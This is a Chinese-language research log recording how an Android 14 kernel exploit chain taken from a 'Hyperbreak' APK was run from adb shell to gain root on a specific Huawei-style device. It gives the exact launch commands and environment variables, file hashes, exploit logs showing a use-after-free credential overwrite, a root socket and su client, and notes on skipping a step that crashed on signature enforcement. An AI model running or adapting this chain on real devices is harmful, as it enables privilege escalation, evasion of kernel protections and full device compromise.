# 25 - 98260 复现：以 shell 身份跑通 `run6157_full.sh` 拿到 root（2026-12-20 13:20）

设备：AMP-AN00 / AY8CUT4C25004074 / 6.1.99-android14-11-g5859fbdbad8c（USB adb）。
前置：[docs/23](23-98260-noroot-feasibility-20261220.md)（98260 无 root 可行性）、
[docs/24](24-hyperbreak-apk-analysis-20261220.md)（Hyperbreak.apk 逆向与 12-15 崩点）。

## 1. 结果

**2026-12-20 13:20:20 起，以 adb shell（uid 2000）在本机直接运行 Hyperbreak 自带的 98260 链
（`/data/local/tmp/magic/98260/run6157_full.sh`），约 25 秒后 rootd 套接字就绪。**
通过它的 su 客户端执行命令，拿到 `uid=0`：

```
$ /data/local/tmp/magic/98260-g5859/pc98260-su -c 'id'
uid=0(root) gid=0(root) groups=0(root) context=u:r:system_server:s0
```

`/proc/self/status`：`Uid: 0 0 0 0`、`Gid: 0 0 0 0`（`Uid/Gid: 0 0 0 0` 与脚本的 `verify_su` 输出一致）。

## 2. 做法（关键：关掉 KernelSU 步骤，不碰 sig_enforce）

复用 12-15 已落盘在设备上的同一套资产（哈希与 APK 内一致）：

- `98260-g5859/exploit-android-key-ptr`：sha256 `25678da88f3769c63c6866f4d61700bb0126279f2033b3b3823eb945da323ba5`
- `98260/run6157_full.sh`：sha256 `8746a05a7901b4b05a807445725faa652907554eabb41013ebd6a7106d01e1da`
- `pc98260-su`：sha256 `8838ab17e38252492df3761b74126855bde8a77ed5ab02255b67ebef81376ab1`

步骤：

1. 清理 12-15 留下的失效 socket `/data/local/tmp/pc98260-root.sock`、归档旧 `98260.log`。
2. 以 `MAGICROOT_98260_KSU=0` 启动官方脚本（setsid 脱离会话）：

```
export MAGICROOT_98260_KSU=0
export MAGICROOT_98260_ATTEMPTS=12
export MAGICROOT_98260_BUDGET_S=180
export MAGICROOT_98260_CHURN_ROUNDS=8
export MAGICROOT_98260_CHURN_PER_CPU=32
export MAGICROOT_98260_WAIT_CAP_S=8
setsid sh /data/local/tmp/magic/98260/run6157_full.sh > /data/local/tmp/magic/run2.out 2>&1 < /dev/null &
```

`MAGICROOT_98260_KSU=0` 的两个作用（对着脚本与 exploit 反汇编核过，见 docs/24 §4.3）：

- 脚本侧 `SIG_WANT=0` → `PC98260_KSU_SIG=0` → exploit 在 cred 成功后**直接 `start_child_ksu()`，
  跳过 `[ksu] zero sig_enforce`**（12-15 崩的就是这一步）→ 子进程 `pc98260_run_rootd()` 监听
  `/data/local/tmp/pc98260-root.sock`，父进程 `pause()` 持页。
- 脚本侧 `KSU_ENABLE=0` → 跳过 KernelSU handoff（输出 `98260_KSU=disabled`、`98260_ROOTD_KEPT`），
  不会去 insmod。

## 3. 本次日志摘录

`98260/run2.out`（脚本主日志）：

```
98260_SIG_ENFORCE=before=Y will_clear=0
98260_CHAIN_BEGIN kernel=6.1.99-android14-11-g5859fbdbad8c time=2026-12-20 13:20:20
98260_BOOT_REASON=/reboot boot_id=482a2966
98260_ASSET_INTEGRITY=ok profile=g5859 files=11
98260_SLIDE_SOURCE=check value=0x125c200000 try=1
98260_EXEC_PID=30454
98260_KSU=disabled
98260_ROOTD_KEPT reason=auto_ksu_disabled_or_not_loaded
98260_SUCCESS=1 reused=0
98260_ROOTD_SOCK=/data/local/tmp/pc98260-root.sock
98260_SU=/data/local/tmp/magic/98260-g5859/pc98260-su
98260_CHAIN_END=OK
```

verify 段（脚本 `verify_su` 经 `pc98260-su` 执行 `id -u; id -g; getenforce; status`）：

```
0
0
Permissive
Uid:	0	0	0	0
Gid:	0	0	0	0
```

`98260.log`（exploit 日志）里 cred 命中的过程：

```
[cred] attempt 1/12 ...  [stream] page_freed=0 ... page miss, retry (stream-only)
[cred] attempt 2/12 ...  [stream] hit pfn=0x8d1e5a ... [cred] installed at 0xffffff8851e5bd78
    [child-cred] uid=4294967176 euid=0 gid=0 egid=0 r=2000     ← 半命中（uid 是 0xffffff88 垃圾值），继续
[cred] attempt 3 ... attempt 4 ...(miss)
[cred] attempt 5 ...     [stream] hit pfn=0xa3d24e
    [child-cred] uid=0 euid=0 gid=0 egid=0 r=2000            ← 命中
    [cred] answer uid=0 euid=0 gid=0 egid=0 r=2000
    [cred] child=30456 holding pages
    [child-cred] starting KSU install
    [rootd] listening at /data/local/tmp/pc98260-root.sock pid=30456
    [cred] asked child to take over (KSU)
```

## 4. 使用 root 与注意事项

- su 客户端：`/data/local/tmp/magic/98260-g5859/pc98260-su -c '<cmd>'`（走 `/data/local/tmp/pc98260-root.sock`）。
- **不要杀 `exploit-android-key-ptr`**（本次父 30454、子 30456 及若干辅助进程保持 pause 持页）。
  脚本注释与 12-15 记录都提示：杀死/回收父进程会把 timer-UAF 的 zombie 交给 init，可能触发
  `posix_cpu_timers_exit` panic。要结束就正常重启。
- root 只活在本 boot（per-boot late-load）；重启后 rootd 与 root 消失，需重跑。
  本次 boot 的 `boot_id` 是先前 43499 实验改写的 `482a2966-d2ff-ffff-5847-4d2a80ffffff`
  （`parked`/`.98260-success` 标记比较用的就是它），不影响本链运行。
- 本次 `sig_enforce` 仍为 `Y`（未动），KernelSU 没加载、没 insmod —— 这是有意为之：
  12-15 那轮加上 `MAGICROOT_98260_KSU=1` 后崩在 `[ksu] zero sig_enforce attempt 1`（docs/24 §5）。
  若下一步要让 98260 顺带起 KernelSU，需要单独验证/绕过那一步。
- 本次 SELinux 为 Permissive（先前 99491/43499 会话留下的状态），verify 里的 `Permissive`
  是 `getenforce` 原样输出；exploit 日志里 `[selinux] enforce=0`。
